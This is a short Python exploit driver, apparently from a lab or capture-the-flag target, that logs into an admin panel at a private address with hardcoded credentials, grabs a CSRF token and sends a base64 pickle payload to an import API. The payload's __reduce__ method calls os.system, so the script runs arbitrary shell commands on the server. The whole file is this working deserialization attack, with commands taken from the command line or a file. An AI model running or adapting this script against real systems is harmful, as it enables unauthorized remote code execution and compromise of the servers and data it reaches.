#!/usr/bin/env python3
"""Direct RCE driver via curl: admin login -> csrf -> pickle import as support user."""
import base64, json, os, subprocess, sys

TARGET = "http://10.10.99.14"
HOST = "admin.crossfire.ulfr"
JAR = "/tmp/cf-jar2.txt"
MKDIR = os.path.dirname(os.path.abspath(__file__))

def bundle(cmd):
    # pickle protocol 4 payload; generated inline to stay self-contained
    import pickle
    class RCE:
        def __reduce__(self):
            return (os.system, (cmd,))
    return base64.b64encode(pickle.dumps(RCE(), protocol=4)).decode()

def curl(args, timeout=120):
    out = subprocess.run(["curl", "-s", "-m", str(timeout), "-H", "Host: " + HOST,
                          "-c", JAR, "-b", JAR] + args,
                         capture_output=True, text=True)
    return out.stdout, out.stderr

def login():
    out, _ = curl(["-X", "POST", TARGET + "/admin/login",
                   "--data", "username=ops-admin&password=T0paz-Archive-61"])
    return out

def token():
    out, _ = curl([TARGET + "/api/token"])
    try:
        return json.loads(out)["csrf"]
    except Exception:
        return None

def imp(csrf, b):
    out, _ = curl(["-X", "POST", TARGET + "/api/import",
                   "-H", "Content-Type: application/json",
                   "-H", "X-CSRF-Token: " + csrf,
                   "--data", json.dumps({"bundle": b})])
    return out

def run(cmd):
    login()
    csrf = token()
    if not csrf:
        print("NO CSRF"); sys.exit(1)
    b = bundle(cmd)
    out = imp(csrf, b)
    print("CSRF=%s IMPORT=%r" % (csrf[:12], out[:120]))
    return out

if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "--file":
        cmd = open(sys.argv[2]).read()
    else:
        cmd = sys.argv[1] if len(sys.argv) > 1 else "id"
    run(cmd)
